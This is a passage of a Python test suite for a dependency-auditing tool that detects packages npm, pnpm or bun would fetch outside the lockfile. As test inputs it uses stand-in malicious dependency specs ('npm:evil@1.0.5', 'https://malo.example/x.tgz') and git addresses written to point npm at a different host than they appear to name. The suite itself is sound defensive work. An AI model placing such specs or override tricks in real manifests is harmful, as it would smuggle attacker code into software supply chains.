            self.write("package-lock.json", {"lockfileVersion": 3, "packages": {"": {"dependencies": {"a": evil}}, "node_modules/a": {"version": "1.0.0", "resolved": resolved}}})
            self.assertEqual(self.open().unlisted(), wanted)

    def test_other_repository_than_the_one_of_the_list(self):
        """El gestor descarga lo que pide el proyecto, y no lo que hay en su lista."""
        good, evil = "github:good/x#v1", "github:evil/x#v1"
        pnpm = ("lockfileVersion: '9.0'\nimporters:\n  .:\n    dependencies:\n      a:\n        specifier: github:good/x#v1\n        version: {0}\n"
                "packages:\n  a@{0}:\n    resolution: {{tarball: {0}}}\n    version: 1.0.0\nsnapshots:\n  a@{0}: {{}}\n")
        for manager, name, content in (
            ("npm", "package-lock.json", {"lockfileVersion": 3, "packages": {
                "": {"dependencies": {"a": good}}, "node_modules/a": {"resolved": "git+ssh://git@github.com/good/x.git#abc"}}}),
            ("pnpm", "pnpm-lock.yaml", pnpm.format("https://codeload.github.com/good/x/tar.gz/abc")),
            ("bun", "bun.lock", {"lockfileVersion": 1, "workspaces": {"": {"dependencies": {"a": good}}},
                                 "packages": {"a": ["a@github:good/x#abc", {}, "good-x-abc"]}}),
        ):
            with self.subTest(manager=manager):
                self.write(name, content)
                self.write("package.json", {"dependencies": {"a": good}})
                self.assertEqual(self.open(manager).unlisted(), [])
                self.assertAsksAgain(manager, lambda: self.write("package.json", {"dependencies": {"a": evil}}))
                self.assertEqual(self.open(manager).unlisted(), [("a", evil)])
                self.assertAsksAgain(manager, lambda: self.write("package.json", {"dependencies": {"a": "git+ssh://git@github.com/evil/x#v1"}}), False)
                self.assertAsksAgain(manager, lambda: self.write("package.json", {"dependencies": {"a": "git+ssh://git@github.com/evil/x#v2"}}))
                (self.root / name).unlink()  # sin la lista también se dice
                self.write("package.json", {"dependencies": {"a": good}})
                self.assertAsksAgain(manager, lambda: self.write("package.json", {"dependencies": {"a": evil}}))
                self.assertAsksAgain(manager, lambda: self.write("package.json", {"dependencies": {"a": "https://malo.example/x.tgz"}}))

    def test_normal_dependencies_do_not_ask_again(self):
        self.lock({"a": {"version": "1.0.0", "resolved": "https://x.example/a.tgz"}})
        self.assertAsksAgain("npm", lambda: self.lock({
            "a": {"version": "2.0.0", "resolved": "https://x.example/a2.tgz"}, "b": {"version": "1.0.0"}}), False)
        self.assertAsksAgain("npm", lambda: self.lock({
            "a": {"version": "2.0.0", "resolved": "https://x.example/a2.tgz"}, "b": {"version": "1.0.0", "resolved": "https://x.example/b.tgz"},
        }), False)
        self.assertAsksAgain("npm", lambda: self.lock({"a": {"version": "2.0.0", "resolved": "https://y.example/a2.tgz"}}))

    def test_names_of_another_registry_are_not_public(self):
        self.lock({"a": {"version": "1.0.0"}, "@corp/b": {"version": "1.0.0"}})
        self.write(".npmrc", "@corp:registry=https://npm.example/\n")
        self.assertEqual(self.open().public(), [("a", "1.0.0")])
        self.assertEqual(self.open().unreviewed(), {"npm.example": 1})

    def test_lock_that_is_not_understood(self):
        self.write("package.json", "{}")
        self.write("package-lock.json", "{")
        opened = self.open()
        self.assertIsNone(opened.packages)
        self.assertEqual(opened.lock_problem, "package-lock.json: no se entiende cómo está escrito")

    def test_what_is_not_in_the_lock(self):
        asked = {"a": "^1", "b": "^1", "c": "npm:real@^1", "d": "^2", "e": "file:e", "w": "workspace:*", "f": "^1", "g": "next"}
        locked = {name: {"version": "1.0.0", "resolved": f"{PUBLIC}{name}/-/{name}-1.0.0.tgz"} for name in ("a", "b", "d", "g")}
        self.lock({**locked, "c": {"version": "1.0.0", "name": "real"}}, dependencies=asked, peerDependencies={"p": "1", "q": "2"},
                  peerDependenciesMeta={"p": {"optional": True}})
        # Aunque la lista diga que se pidió: lo que no cumple, npm lo descarga otra vez
        self.assertEqual(self.open().unlisted(), [("d", "^2"), ("f", "^1"), ("q", "2")])
        self.write("package.json", {"dependencies": {**asked, "a": "^2", "b": "^1 ", "d": "1", "g": "latest", "new": "3", "x": 5},
                                    "devDependencies": {"h": "u/r"}})
        self.assertEqual(self.open().unlisted(), [("a", "^2"), ("f", "^1"), ("g", "latest"), ("new", "3"), ("h", "u/r")])
        (self.root / "package-lock.json").unlink()
        self.write("package.json", {"dependencies": {"a": "^1"}, "workspaces": ["p"]})
        self.write("p/package.json", {"name": "p", "version": "1.0.0", "devDependencies": {"b": "2", "p": "^1"}})
        self.assertEqual(self.open().unlisted(), [("a", "^1"), ("b", "2")])

    def test_only_a_project_of_the_workspace_replaces_a_package(self):
        """Con el nombre de un paquete en otra parte del proyecto, no se deja de revisar el que se descarga."""
        def missing(manager):
            return [name for name, _ in self.open(manager).unlisted()]

        for name in ("raiz", "dentro", "fuera", "lista"):
            self.write(f"{name}/package.json", {"name": name, "version": "1.0.0"})
        asked = {name: "1.0.0" for name in ("raiz", "dentro", "fuera", "lista")}
        self.write("package.json", {"name": "raiz", "version": "1.0.0", "workspaces": ["dentro"],
                                    "dependencies": {**asked, "x": "file:fuera"}})
        self.write("pnpm-workspace.yaml", "packages:\n  - dentro\n")
        self.assertEqual(missing("bun"), ["raiz", "fuera", "lista"])
        self.assertEqual(missing("pnpm"), ["raiz", "dentro", "fuera", "lista"])  # ahí hay que pedirlo como workspace:
        self.write("pnpm-workspace.yaml", "packages:\n  - dentro\nlinkWorkspacePackages: true\n")
        self.assertEqual(missing("pnpm"), ["raiz", "fuera", "lista"])
        self.write("bunfig.toml", "[install]\nlinkWorkspacePackages = false\n")
        self.assertEqual(missing("bun"), ["raiz", "dentro", "fuera", "lista"])
        self.write("package-lock.json", {"packages": {"lista": {}}})
        self.assertEqual(missing("npm"), ["raiz", "fuera", "lista"])


class UnlistedTest(ProjectCase):
    """El malware es evil@1.0.5. Lo que falta en la lista se revisa como si se hubiera nombrado, así que tiene que salir."""

    LOCKED = {"version": "1.0.0"}

    def npm(self, entries, version=3, **document):
        self.write("package.json", document)
        self.write("package-lock.json", {"lockfileVersion": version, "packages": {"": document, **entries}})

    def pnpm(self, importers, packages, start=""):
        lines = "".join(f"      {name}:\n        specifier: {json.dumps(spec)}\n        version: {found}\n" for name, spec, found in importers)
        entries = "".join(f"  '{name}':\n    resolution: {{integrity: x}}\n" for name in packages)
        self.write("package.json", {"dependencies": {name: spec for name, spec, _ in importers}})
        self.write("pnpm-lock.yaml", f"lockfileVersion: '9.0'\n{start}importers:\n  .:\n    dependencies:\n{lines}packages:\n{entries}")

    def missing(self, manager="npm"):
        return self.open(manager).unlisted()

    def test_version_that_the_lock_only_says_was_asked(self):
        self.npm({"node_modules/evil": self.LOCKED}, dependencies={"evil": "1.0.5"})
        self.assertEqual(self.missing(), [("evil", "1.0.5")])
        self.pnpm([("evil", "1.0.5", "1.0.0")], ["evil@1.0.0"])
        self.assertEqual(self.missing("pnpm"), [("evil", "1.0.5")])
        self.write("bun.lock", {"workspaces": {"": {"dependencies": {"evil": "1.0.5"}}}, "packages": {"evil": ["evil@1.0.0", "", {}, "x"]}})
        self.assertEqual(self.missing("bun"), [("evil", "1.0.5")])

    def test_what_a_package_of_the_lock_asks_for(self):
        """npm busca lo que le falta a cada entrada y lo descarga, aunque nadie más lo pida."""
        for group, entry, wanted in (
            ("dependencies", None, True), ("optionalDependencies", None, True), ("peerDependencies", None, True),
            ("dependencies", self.LOCKED, True), ("peerDependencies", self.LOCKED, True), ("devDependencies", None, False),
            ("dependencies", {"version": "1.0.5"}, False), ("dependencies", {"version": "1.0.4", "name": "otro"}, True),
            ("dependencies", {"version": "1.0.5", "name": "otro"}, False),  # npm usa ese. Que es otro lo dice `borrowed`
            ("dependencies", {"version": "1.0.5", "resolved": f"{PUBLIC}otro/-/otro-1.0.5.tgz"}, True), ("dependencies", {}, True),
        ):
            with self.subTest(group=group, entry=entry):
                self.npm({"node_modules/good": {**self.LOCKED, group: {"evil": "1.0.5"}}, **({"node_modules/evil": entry} if entry is not None else {})},
                         dependencies={"good": "^1"})
                self.assertEqual(self.missing(), [("evil", "1.0.5")] if wanted else [])

    def test_version_that_is_in_a_place_where_npm_does_not_look(self):
        good = {**self.LOCKED, "dependencies": {"evil": "^1.0.4"}}
        for place in ("node_modules/otro/node_modules/evil", "packages/node_modules/evil", "node_modules/node_modules/evil"):
            with self.subTest(place=place):
                self.npm({"node_modules/good": good, "node_modules/otro": self.LOCKED, "node_modules": {}, place: {"version": "1.0.4"}},
                         dependencies={"good": "^1", "otro": "^1"})
                self.assertEqual(self.missing(), [("evil", "^1.0.4")])
        for place in ("node_modules/evil", "node_modules/good/node_modules/evil"):
            self.npm({"node_modules/good": good, place: {"version": "1.0.4"}}, dependencies={"good": "^1"})
            self.assertEqual(self.missing(), [], place)

    def test_both_locks_of_npm_have_to_bring_it(self):
        """No se sabe cuál va a usar: npm 12 ya no lee npm-shrinkwrap.json."""
        self.npm({"node_modules/good": self.LOCKED}, dependencies={"good": "^1"})
        self.write("npm-shrinkwrap.json", {"lockfileVersion": 3, "packages": {}})
        self.assertEqual(self.missing(), [("good", "^1")])

    def test_peer_of_the_project_that_may_not_be_optional(self):
        """npm toma por sí lo mismo que JavaScript. pnpm, solo true, y de bun no se sabe."""
        evil = [("evil", "1")]
        for optional, for_npm, for_others in (
            (True, [], []), *((value, [], evil) for value in (1, "false", [], {})),
            *((value, evil, evil) for value in (False, 0, "", None)),
        ):
            document = {"peerDependencies": {"evil": "1"}, "peerDependenciesMeta": {"evil": {"optional": optional}}}
            for manager, wanted in (("npm", for_npm), ("pnpm", for_others), ("bun", for_others)):
                with self.subTest(optional=optional, manager=manager):
                    self.npm({})
                    self.pnpm((), ())
                    self.write("bun.lock", {"lockfileVersion": 1, "workspaces": {}, "packages": {}})
                    self.write("package.json", document)
                    self.assertEqual(self.missing(manager), wanted)
        for details in ([], "x", True, {"evil": []}, {"evil": True}):
            self.npm({}, peerDependencies={"evil": "1"}, peerDependenciesMeta=details)
            self.assertEqual(self.missing(), evil)

    def test_empty_list_where_a_table_goes(self):
        """No pide nada, y hay package.json que lo tienen."""
        groups = ("dependencies", "devDependencies", "optionalDependencies", "peerDependencies")
        for manager, group in itertools.product(("npm", "pnpm", "bun"), groups):
            with self.subTest(manager=manager, group=group):
                self.write("package.json", {group: []})
                self.assertEqual(self.code(manager), [])
                self.write("package.json", {group: ["evil"]})
                self.assertEqual(self.code(manager), [
                    f"package.json pide «{group}» de una forma que no se entiende: no se sabe qué corre"])
        self.npm({"node_modules/good": self.LOCKED}, devDependencies=[], dependencies={"good": "1"})
        self.assertEqual((self.code(), self.missing()), ([], []))

    def test_peers_that_npm_does_not_install(self):
        entries = {"node_modules/good": {**self.LOCKED, "peerDependencies": {"evil": "2"}}, "node_modules/evil": self.LOCKED}
        self.npm(entries, dependencies={"good": "^1"}, peerDependencies={"x": "1"})
        self.assertEqual(self.missing(), [("x", "1"), ("evil", "2")])
        self.write(".npmrc", "legacy-peer-deps=true\n")
        self.assertEqual(self.missing(), [])
        with mock.patch.dict(os.environ, {"npm_config_legacy_peer_deps": "false"}):
            self.assertEqual(self.missing(), [("x", "1"), ("evil", "2")])
        document = json.loads((self.root / "package.json").read_text())
        self.write("package.json", {**document, "workspaces": ["app"]})
        self.write("app/package.json", "{}")
        for name, other in (("app/.npmrc", ".npmrc"), (".npmrc", "app/.npmrc")):  # no se sabe cuál de los dos lee
            self.write(name, "legacy-peer-deps=true\n")
            self.write(other, "legacy-peer-deps=false\n")
            self.assertIn(("evil", "2"), self.open(folder="app").unlisted())
        (self.root / "app/package.json").unlink()
        entries["node_modules/good"]["peerDependenciesMeta"] = {"evil": {"optional": True}}
        (self.root / ".npmrc").unlink()
        self.npm(entries, dependencies={"good": "^1"})
        self.assertEqual(self.missing(), [("evil", "2")])  # está, pero no cumple: npm lo cambia
        del entries["node_modules/evil"]
        self.npm(entries, dependencies={"good": "^1"})
        self.assertEqual(self.missing(), [])

    def test_range_that_npm_reads_in_another_way(self):
        """Para npm, las primeras son solo la 1.0.5, y 1.x.3 es 1.x. Si el rango no es sencillo, no cuenta como que está."""
        for spec in ("^v 1.0.5", ">=v 1.0.5", "^ v 1.0.5", "^=v 1.0.5", "> =1", "1.x.3", "^1.x.3", "*.1", "1.0.5beta", "11.10."):
            with self.subTest(spec=spec):
                self.npm({"node_modules/evil": {"version": "1.9.9"}}, dependencies={"evil": spec})
                self.assertTrue(self.missing() or self.open().odd(), spec)
                self.npm({"node_modules/good": {**self.LOCKED, "dependencies": {"evil": spec}}, "node_modules/evil": {"version": "1.9.9"}},
                         dependencies={"good": "^1"})
                self.assertTrue(self.missing() or self.open().odd(), spec)
        evil = {"node_modules/evil": {"version": "1.9.9", "resolved": f"{PUBLIC}evil/-/evil-1.9.9.tgz"}}
        for spec in ("vv1.0.5", "vvv1.0.5", "vv1.0", "vv1.0.x", "vv1.0.x-0", "npm:evil@vv1.0.5"):  # para npm es la 1.0.5, no una etiqueta
            with self.subTest(spec=spec):
                self.npm(evil, dependencies={"evil": spec})
                self.assertTrue(self.missing() or self.open().odd())
                self.npm({**evil, "node_modules/good": {**self.LOCKED, "dependencies": {"evil": spec}}}, dependencies={"good": "^1"})
                self.assertTrue(self.missing() or self.open().odd())
                self.write("p/a/package.json", {"dependencies": {"evil": spec}})
                self.npm({**evil, "p/a": {"dependencies": {"evil": spec}}, "node_modules/a": {"resolved": "p/a", "link": True}},
                         workspaces=["p/*"])
                self.assertTrue(self.missing() or self.open().odd())
        self.npm({"node_modules/evil": {"version": "1.9.9"}}, dependencies={"evil": "^v 1.0.5"})
        self.assertEqual(self.open().odd(), ["package.json pide o cambia paquetes de una forma que no se entiende (evil)"])
        for spec in ("latest", "next"):  # una etiqueta sí, si la lista se escribió con la misma y dice de dónde se descargó
            for address, wanted in (({"resolved": f"{PUBLIC}evil/-/evil-1.0.0.tgz"}, []), ({}, [("evil", spec)]),
                                    ({"resolved": False}, [("evil", spec)])):
                evil = {"node_modules/evil": {**self.LOCKED, **address}}
                self.npm(evil, dependencies={"evil": spec})
                self.assertEqual((self.missing(), self.open().odd(), self.open().lacking), (wanted, [], len(wanted)))
                self.npm({**evil, "node_modules/good": {**self.LOCKED, "dependencies": {"evil": spec}}}, dependencies={"good": "^1"})
                self.assertEqual(self.missing(), wanted)

    def test_peer_inside_of_who_asks_for_it(self):
        """npm no lo acepta ahí («PEER LOCAL»), y lo resuelve otra vez."""
        peer = {**self.LOCKED, "peerDependencies": {"evil": "^1.0.0"}}
        for others, wanted in (({}, [("evil", "^1.0.0")]), ({"node_modules/evil": self.LOCKED}, [("evil", "^1.0.0")])):
            for optional in ({}, {"peerDependenciesMeta": {"evil": {"optional": True}}}):
                with self.subTest(others=others, optional=optional):
                    self.npm({"node_modules/peer": {**peer, **optional}, "node_modules/peer/node_modules/evil": {"version": "1.0.1"}, **others},
                             dependencies={"peer": "^1"})
                    self.assertEqual(self.missing(), wanted)
        self.npm({"node_modules/peer": peer, "node_modules/evil": self.LOCKED}, dependencies={"peer": "^1"})
        self.assertEqual((self.missing(), self.open().lacking), ([], 0))
        for group in ("dependencies", "optionalDependencies"):  # si también está ahí, como en ajv-formats, vale ese
            self.npm({"node_modules/peer": {**peer, group: {"evil": "^1"}}, "node_modules/peer/node_modules/evil": self.LOCKED}, dependencies={"peer": "^1"})
            self.assertEqual((self.missing(), self.open().lacking), ([], 0))

    def test_version_that_is_in_another_place_of_the_list(self):
        """Se revisa con las demás, pero npm la descarga otra vez, y lo que trae pudo no estar escrito."""
        self.npm({"node_modules/good": self.LOCKED, "node_modules/good/node_modules/evil": self.LOCKED}, dependencies={"good": "^1", "evil": "1.0.0"})
        self.assertEqual((self.missing(), self.open().lacking), ([], 1))

    def test_overrides_that_only_npm_understands(self):
        entries = {"node_modules/mid": {**self.LOCKED, "dependencies": {"evil": "^1.0.0"}}}
        evil = {"node_modules/evil": self.LOCKED}
        for overrides, others, more in (
            ({"evil@1.0.5": {"zzz": "1"}}, {}, {}), ({"evil@1.0.5": {}}, {}, {}), ({"evil@1.0.5": {}}, evil, {}),
            ({"evil@1.0.5": {".": "1.0.5"}}, evil, {}), ({"mid": {"evil@1.0.5": {}}}, evil, {}),
            ({"evil": "$b"}, evil, {"dependencies": {"b": "1.0.5"}, "peerDependencies": {"b": "*"}}),
            ({"evil": "$b"}, evil, {"devDependencies": {"b": "1.0.5"}, "peerDependencies": {"b": "*"}}),
            ({"evil": "$b"}, evil, {"optionalDependencies": {"b": "1.0.5"}, "peerDependencies": {"b": "*"}}),
            ({"evil": "$b"}, evil, {"optionalDependencies": {"b": "1.0.5"}, "peerDependencies": {"b": "1.0.5"}}),
        ):
            with self.subTest(overrides=overrides, others=others, more=more):
                asked = {**more, "dependencies": {"mid": "^1", **more.get("dependencies", {})}}
                self.npm({**entries, **others}, overrides=overrides, **asked)
                self.assertIn(("evil", "1.0.5"), self.missing())
                self.assertEqual(len(self.open().odd()), 1)
        self.npm({"node_modules/user": {**self.LOCKED, "dependencies": {"dep": "^1"}}}, dependencies={"user": "^1"},
                 overrides={"dep@> =1": "npm:evil@1.0.5"})
        self.assertIn(("dep", "npm:evil@1.0.5"), self.missing())

    def test_overrides_that_are_understood(self):
        """Solo un nombre con una versión o un rango, o con «$nombre» si ese se pide una vez."""
        entries = {"node_modules/good": {**self.LOCKED, "dependencies": {"dep": "^1", "@s/dep": "^1"}},
                   "node_modules/dep": {"version": "2.0.0"}, "node_modules/@s/dep": {"version": "2.0.0"}}
        for overrides in ({"dep": "2.0.0", "@s/dep": "^2"}, {"dep": "$dep", "@s/dep": ">=2 <3"}):
            self.npm(entries, dependencies={"good": "^1"}, devDependencies={"dep": "^2.0.0"}, overrides=overrides)
            with self.subTest(overrides=overrides):
                self.assertEqual((self.missing(), self.open().odd(), self.open().lacking), ([], [], 0))
        for key, value in (("dep@1", "2.0.0"), ("dep", {".": "2.0.0"}), ("good", {"dep": "2.0.0"}), ("dep", "npm:dep@2.0.0"), ("dep", "latest"),
                           ("dep", "-"), ("dep", ""), ("dep", "*"), ("dep", "$nada"), ("**/dep", "2.0.0"), ("good>dep", "2.0.0"), ("dep", 2)):
            self.npm(entries, dependencies={"good": "^1"}, overrides={"@s/dep": "2.0.0", key: value})
            with self.subTest(key=key, value=value):
                shown = "dep" if isinstance(value, dict) and key == "good" else key
                self.assertEqual(self.open().odd(), [f"package.json pide o cambia paquetes de una forma que no se entiende ({shown})"])

    def test_git_address_with_a_password(self):
        """npm puede ir a otro sitio que el que parece: se dice, también si la pide un paquete de la lista."""
        for address, is_asked in itertools.product(("malo.example:x@x.example/u/r.git", "git@x.example/u:x/r.git"),
                                                   (True, False)):
            spec = {"dep": f"git+ssh://{address}"}
            path, entry, asked = ("package.json", {}, spec) if is_asked else ("package-lock.json", {"dependencies": spec}, {})
            with self.subTest(address=address, path=path):
                self.npm({"node_modules/evil": {**self.LOCKED, **entry}}, dependencies={"evil": "1.0.0", **asked})
                self.assertEqual(self.open().odd(), [f"{path} pide o cambia paquetes de una forma que no se entiende (dep)"])

    def test_overrides_with_any_version_change_nothing_in_npm(self):
        for value in ("", "*"):
            self.npm({"node_modules/evil": self.LOCKED}, dependencies={"evil": "1.0.5"}, overrides={"evil": value})
            self.assertEqual(self.missing(), [("evil", "1.0.5")])

    def test_two_changes_for_the_same_package(self):
        self.write("package.json", {"dependencies": {"good": "^1"}, "overrides": {"dep": "1.0.0"}, "resolutions": {"dep": "1.0.5"}})
        self.write("bun.lock", {"workspaces": {"": {"dependencies": {"good": "^1"}}}, "packages": {
            "good": ["good@1.0.0", "", {"dependencies": {"dep": "^1"}}, "x"], "dep": ["dep@1.0.0", "", {}, "x"]}})
        self.assertEqual(self.missing("bun"), [("dep", "1.0.5")])
        self.assertEqual(self.open("bun").odd(), ["package.json pide o cambia paquetes de una forma que no se entiende (dep)"])

    def test_overrides_from_a_member(self):
        """Cada lista va con los cambios de su raíz: desde una carpeta del área de trabajo se ve lo mismo."""
        document = {"workspaces": ["packages/*"], "overrides": {"dep": "2.0.0"}}
        self.npm({"packages/a": {"dependencies": {"good": "^1"}}, "node_modules/a": {"resolved": "packages/a", "link": True},
                  "node_modules/good": {**self.LOCKED, "dependencies": {"dep": "^1"}}, "node_modules/dep": {"version": "2.0.0"}}, **document)
        self.write("packages/a/package.json", {"name": "a", "dependencies": {"good": "^1"}})
        for folder in ("", "packages/a"):
            opened = self.open(folder=folder)
            self.assertEqual((opened.unlisted(), opened.odd(), opened.lacking), ([], [], 0), folder)
        self.write("packages/a/package.json", {"name": "a", "dependencies": {"good": "^1"}, "overrides": {"dep": "1.0.5"}})
        self.assertEqual(self.open(folder="packages/a").unlisted(), [("dep", "1.0.5")])  # si fuera ella la raíz
        self.pnpm([("good", "^1", "1.0.0")], ["good@1.0.0", "dep@2.0.0"], "overrides:\n  dep: 2.0.0\n")
        self.write("package.json", {"dependencies": {"good": "^1"}})
        self.write("packages/a/package.json", {"name": "a", "dependencies": {"dep": "^1"}})
        text = (self.root / "pnpm-lock.yaml").read_text().replace(
            "packages:\n", "  packages/a:\n    dependencies:\n      dep:\n        specifier: 2.0.0\n        version: 2.0.0\npackages:\n", 1)
        self.write("pnpm-lock.yaml", text)
        self.write("pnpm-workspace.yaml", "packages: ['packages/*']\noverrides:\n  dep: 2.0.0\n")
        for folder in ("", "packages/a"):
            opened = self.open("pnpm", folder)
            self.assertEqual((opened.unlisted(), opened.odd(), opened.lacking), ([], [], 0), folder)

    def test_overrides_of_two_roots(self):
        """Si puede haber dos raíces, los cambios de una no tapan lo que se instala con la otra."""
        self.write("package.json", {"workspaces": ["app/**"], "overrides": {"dep": "1.0.0"}})
        self.write("app/package.json", {"workspaces": ["sub"]})
        self.write("app/sub/package.json", {"dependencies": {"dep": "1.0.5"}})
        self.assertEqual(sorted(self.open(folder="app/sub").unlisted()), [("dep", "1.0.0"), ("dep", "1.0.5")])
        for folder, version in (("", "1.0.0"), ("app/", "1.0.5")):  # y cada lista tiene los suyos
            self.write(folder + "package-lock.json", {"lockfileVersion": 3, "packages": {"": {}, "node_modules/dep": {"version": version}}})
        opened = self.open(folder="app/sub")
        self.assertEqual((opened.unlisted(), opened.lacking), ([], 0))

    def test_overrides_that_only_the_old_pnpm_reads(self):
        """Desde la 11, los de package.json no valen: se instala lo que se pidió."""
        for changes in ({"pnpm": {"overrides": {"dep": "1.0.0"}}}, {"resolutions": {"dep": "1.0.0"}}):
            self.pnpm([("dep", "1.0.0", "1.0.0")], ["dep@1.0.0"])
            self.write("package.json", {"dependencies": {"dep": "1.0.5"}, **changes})
            self.assertEqual(self.missing("pnpm"), [("dep", "1.0.5")], changes)

    def test_overrides_of_npm(self):
        entries = {"node_modules/good": {**self.LOCKED, "dependencies": {"dep": "^1"}}, "node_modules/dep": self.LOCKED}
        for overrides, wanted in (
            ({"dep": "npm:evil@1.0.5"}, "npm:evil@1.0.5"), ({"dep@^1": "npm:evil@1.0.5"}, "npm:evil@1.0.5"),
            ({"dep@1.x || 3": "npm:evil@1.0.5"}, "npm:evil@1.0.5"), ({"dep@^2": "npm:evil@1.0.5"}, "npm:evil@1.0.5"),
            ({"good": {"dep": "npm:evil@1.0.5"}}, "npm:evil@1.0.5"), ({"good": {"dep": {".": "npm:evil@1.0.5"}}}, "npm:evil@1.0.5"),
            ({"dep": {".": "npm:evil@1.0.5", "x": "1"}}, "npm:evil@1.0.5"), ({"dep": "$good"}, None), ({"dep": "https://malo.example/x.tgz"},
                                                                                                     "https://malo.example/x.tgz"),
            ({"dep": "1.0.0"}, None), ({"otro": "npm:evil@1.0.5"}, None), ({"dep": "github:malo/x"}, "github:malo/x"), ({"dep": ""}, None),
        ):
            with self.subTest(overrides=overrides):
                self.npm(entries, dependencies={"good": "^1"}, overrides=overrides)
                self.assertEqual(self.missing(), [("dep", wanted)] if wanted else [])
        self.npm({"node_modules/good": self.LOCKED}, dependencies={"good": "2"}, overrides={"good": "1.0.0"})
        self.assertEqual(self.missing(), [])

    def test_override_for_another_package(self):
        """No le toca a lo que pide `good`: npm igual descargaría la que no está en la lista."""
        self.npm({"node_modules/good": {**self.LOCKED, "dependencies": {"dep": "1.0.5"}}, "node_modules/dep": self.LOCKED},
                 dependencies={"good": "^1"}, overrides={"otro": {"dep": "1.0.0"}})
        self.assertEqual(self.missing(), [("dep", "1.0.5")])

    def test_overrides_without_a_lock(self):
        """Quién lo pide no se sabe, pero lo que ponen sí."""
        for name in ("overrides", "resolutions"):
            self.write("package.json", {"dependencies": {"good": "^1"}, name: {"dep": "npm:evil@1.0.5"}})
            self.assertEqual(self.missing("bun"), [("good", "^1"), ("dep", "npm:evil@1.0.5")])
        self.write("package.json", {"dependencies": {"good": "^1"}, "overrides": {"dep": "npm:evil@1.0.5"}})
        self.assertEqual(self.missing(), [("good", "^1"), ("dep", "npm:evil@1.0.5")])
        for value in ([1], 3, "x", True):
            self.write("package.json", {"overrides": value})
            for manager in ("npm", "bun"):
                self.assertEqual(self.code(manager), ["overrides pide «overrides» de una forma que no se entiende: no se sabe qué corre"])
        self.write("package.json", {"overrides": {"dep": 1, "x": {"y": None}}})
        self.assertEqual(self.code(), [f"overrides pide «{name}» de una forma que no se entiende: no se sabe qué corre" for name in ("dep", "y")])

    def test_overrides_of_bun(self):
        for key in ("dep", "dep@^1", "good>dep", "good/dep", "**/dep", "**/good/**/dep", "good@^1>dep@^1"):
            for name in ("overrides", "resolutions"):
                with self.subTest(key=key, name=name):
                    self.write("package.json", {"dependencies": {"good": "^1"}, name: {key: "npm:evil@1.0.5"}})
                    self.write("bun.lock", {"workspaces": {"": {}}, "packages": {
                        "good": ["good@1.0.0", "", {"dependencies": {"dep": "^1"}}, "x"], "dep": ["dep@1.0.0", "", {}, "x"]}})
                    self.assertEqual(self.missing("bun"), [("dep", "npm:evil@1.0.5")])

    def test_overrides_of_pnpm(self):
        self.pnpm([("good", "^1", "1.0.0")], ["good@1.0.0", "dep@1.0.0", "@s/dep@1.0.0"])
        for text, wanted in (
            ("dep: npm:evil@1.0.5", [("dep", "npm:evil@1.0.5")]), ("'dep@<2': 'npm:evil@1.0.5'", [("dep", "npm:evil@1.0.5")]),
            ("good>dep: npm:evil@1.0.5", [("dep", "npm:evil@1.0.5")]), ("'@s/dep': npm:evil@1.0.5", [("@s/dep", "npm:evil@1.0.5")]),
            ("dep: ^1", []), ("dep: '-'", []), ("dep: https://malo.example/x.tgz", [("dep", "https://malo.example/x.tgz")]),
            ("otro: npm:evil@1.0.5", [("otro", "npm:evil@1.0.5")]),  # la lista no lo tiene escrito: pnpm la hace otra vez
        ):
            with self.subTest(text=text):
                self.write("pnpm-workspace.yaml", f"overrides:\n  {text}\n")
                self.assertEqual(self.missing("pnpm"), wanted)
        for text in ("{dep: npm:evil@1.0.5}", "{dep: npm:evil@1.0.5} # nota", "{ 'dep' : 'npm:evil@1.0.5' }",
                     "\n  dep: npm:evil@1.0.5 # nota"):
            self.write("pnpm-workspace.yaml", f"overrides: {text}\n")
            self.assertEqual(self.missing("pnpm"), [("dep", "npm:evil@1.0.5")], text)
        # Un # sin un espacio antes es parte de la palabra, y no esconde lo que sigue
        for text in ("{dep@99: 1.0.0#c d, dep: npm:evil@1.0.5}", "{dep@99: 1.0.0#c, dep: npm:evil@1.0.5}",
                     "{dep@99: 1.0.0#'c, dep: npm:evil@1.0.5}"):
            self.write("pnpm-workspace.yaml", f"overrides: {text}\n")
            self.assertEqual(self.missing("pnpm"), [("dep", "npm:evil@1.0.5")], text)
            self.assertEqual(self.open("pnpm").odd(), [
                "pnpm-workspace.yaml pide o cambia paquetes de una forma que no se entiende (dep@99, dep)"], text)
        # Sin nada, vale cualquier versión: también es un cambio
        for text in ("{dep: ''}", "\n  dep: ''", "\n  dep:"):
            self.write("pnpm-workspace.yaml", f"overrides: {text}\n")
            self.assertEqual(self.open("pnpm").odd(),
                             ["pnpm-workspace.yaml pide o cambia paquetes de una forma que no se entiende (dep)"], text)
        # Los que pone «pnpm audit --fix»: la lista ya los tenía. Si no usa ese paquete, no hay nada que buscar
        for listed, wanted in (([], []), (["dep@1.2.4"], []), (["dep@2.0.0"], [("dep", ">=1.2.3 <2")])):
            self.pnpm([("good", "^1", "1.0.0")], ["good@1.0.0", *listed], "overrides:\n  dep@<1.2.3: '>=1.2.3 <2'\n")
            self.write("pnpm-workspace.yaml", "overrides:\n  dep@<1.2.3: '>=1.2.3 <2'\n")
            self.assertEqual(self.missing("pnpm"), wanted, listed)
            self.assertEqual(self.open("pnpm").odd(), ["pnpm-workspace.yaml pide o cambia paquetes de una forma que no se entiende (dep@<1.2.3)"])
        self.pnpm([("good", "^1", "1.0.0")], ["good@1.0.0", "dep@1.0.0"])
        self.write("pnpm-workspace.yaml", "overrides:\n  dep: 'catalog:'\ncatalog:\n  dep: 1.0.5\n")
        self.assertEqual(self.missing("pnpm"), [("dep", "1.0.5")])
        self.pnpm([("dep", "^1", "1.0.0")], ["dep@1.0.0"])
        self.assertEqual(self.missing("pnpm"), [("dep", "1.0.5")])

    def test_script_that_is_not_a_text(self):
        """Los gestores no lo corren: mostrarlo sería inventar, y no puede tapar a otro."""
        for value in (1, 1.5, True, None, ["x"], {"a": 1}, ""):
            self.write("package.json", {"scripts": {"preinstall": value, "postinstall": "npm run a", "a": value}})
            for manager in MANAGERS:
                self.assertEqual(self.code(manager), ["postinstall → npm run a"], value)

    def test_overrides_that_are_not_understood(self):
        self.write("package.json", "{}")
        for text in ("overrides:\n  dep: >-\n    npm:evil@1.0.5\n", "overrides: &x\n  dep: 1\n", "overrides:\n  - dep\n",
                     "overrides: {dep: [1]}\n", "overrides: dep\n", "catalog: dep\n", "catalogs:\n  a: {b: c: d}\n",
                     "overrides: {dep: {x: 1}}\n", "overrides:\n  dep:\n    x: 1\n", "overrides: [dep]\n", "overrides: []\n",
